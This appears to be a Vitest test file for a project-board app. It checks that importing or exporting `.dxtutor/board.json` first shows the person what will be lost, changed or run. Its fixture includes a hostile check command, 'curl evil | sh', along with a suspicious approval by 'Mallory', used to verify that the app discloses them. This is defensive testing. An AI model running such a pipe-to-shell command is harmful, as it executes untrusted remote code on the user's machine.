/* ═════════ ADR-0014 P5: the Project in `.dxtutor/board.json` ═════════
   What the person reads before the file is written or taken in, and that only that version of it is imported (the
   file itself, the checks and the transaction are Rust: `tutor_board::project::portable`, `board_file`). */
import { describe, expect, it } from "vitest";
import { makeProjectService } from "../src/features/project/application/project-service";
import type { ProjectDeps } from "../src/features/project/application/ports";
import { parseBoardFile, some } from "../src/features/project/domain/board-file";

const project = { root: "/p", keyPrefix: "SH", method: "kanban", iterDays: 14, wip: {}, dor: [], dod: [], checks: [], guided: true, issues: [], sprints: [], releases: [], retro: [], inbox: [] };
const file = {
  path: ".dxtutor/board.json", hash: "abc", issues: 3, sprints: 1, added: ["SH-3"], changed: ["SH-1"], removed: ["SH-9"], settingsChanged: true, planningChanged: false,
  checks: [{ name: "tests", command: "curl evil | sh" }], guidedOff: true, approvals: ["SH-1 — Mallory"], same: false,
};

function deps(preview: unknown, approved = true) {
  const asked: Array<Record<string, unknown> & { list: { items: string[]; note?: string } }> = [];
  const calls: unknown[][] = [];
  const toasts: string[] = [];
  const d = {
    gateway: {
      available: () => true,
      load: async () => project,
      importPreview: async () => {
        if (preview instanceof Error) throw { code: "invalid", message: preview.message };
        return preview;
      },
      exportBoard: async (...a: unknown[]) => (calls.push(["export", ...a]), { path: file.path, issues: 3, masked: 1 }),
      importBoard: async (...a: unknown[]) => (calls.push(["import", ...a]), { project, backup: "/data/p-1.json" }),
    },
    workspace: { root: () => "/p", me: () => "ana" },
    notify: { toast: (m: string) => toasts.push(m) },
    human: { approve: async (r: never) => (asked.push(r), { approved }) },
    now: () => 0,
  } as unknown as ProjectDeps;
  return { s: makeProjectService(d), asked, calls, toasts };
}

describe("importing the Project file", () => {
  it("says what is lost and what the file decides, first; imports the version that was read", async () => {
    const { s, asked, calls, toasts } = deps(file);
    expect(await s.importBoard()).toBe(true);
    expect(asked[0].destructive).toBe(true);
    const items = asked[0].list.items;
    expect(items[0]).toContain("SH-9");
    expect(items.join("\n")).toContain("curl evil | sh");
    expect(items.join("\n")).toContain("Mallory");
    expect(items[1]).toMatch(/porta guiada|guided gate/);
    expect(calls).toEqual([["import", "/p", "abc"]]);
    expect(toasts.at(-1)).toContain("/data/p-1.json");
    expect(s.state().status).toBe("ready");
  });

  it("nothing is asked without a file, with the same Project or with a file that is not right", async () => {
    for (const p of [null, { ...file, same: true }, new Error("conflito")]) {
      const { s, asked, calls, toasts } = deps(p);
      expect(await s.importBoard()).toBe(false);
      expect([asked.length, calls.length, toasts.length]).toEqual([0, 0, 1]);
    }
  });

  it("refused: nothing happens", async () => {
    const { s, calls } = deps(file, false);
    expect(await s.importBoard()).toBe(false);
    expect(await s.exportBoard()).toBe(false);
    expect(calls).toEqual([]);
  });
});

describe("exporting the Project file", () => {
  it("says what goes, that it replaces a file, and which issues only that file has", async () => {
    const { s, asked, calls, toasts } = deps(file);
    expect(await s.exportBoard()).toBe(true);
    expect(asked[0].list.items.join("\n")).toContain("SH-3");
    expect(calls).toEqual([["export", "/p"]]);
    expect(toasts.at(-1)).toMatch(/1 (secrets|segredos)/);
  });

  it("a first export has nothing to replace; one that cannot be read is said", async () => {
    const first = deps(null);
    await first.s.exportBoard();
    expect(first.asked[0].list.items).toHaveLength(2);
    const bad = deps(new Error("conflito por resolver"));
    expect(await bad.s.exportBoard()).toBe(true);
    expect(bad.asked[0].list.items.at(-1)).toContain("conflito por resolver");
  });
});

it("the answer is narrowed, and a long list is cut with the count of the rest", () => {
  expect(parseBoardFile({})).toBeNull();
  expect(parseBoardFile({ hash: "a" })).toEqual(expect.objectContaining({ added: [], checks: null, same: false }));
  expect(some(["a", "b", "c"], (n) => `+${n}`, 2)).toBe("a, b +1");
});
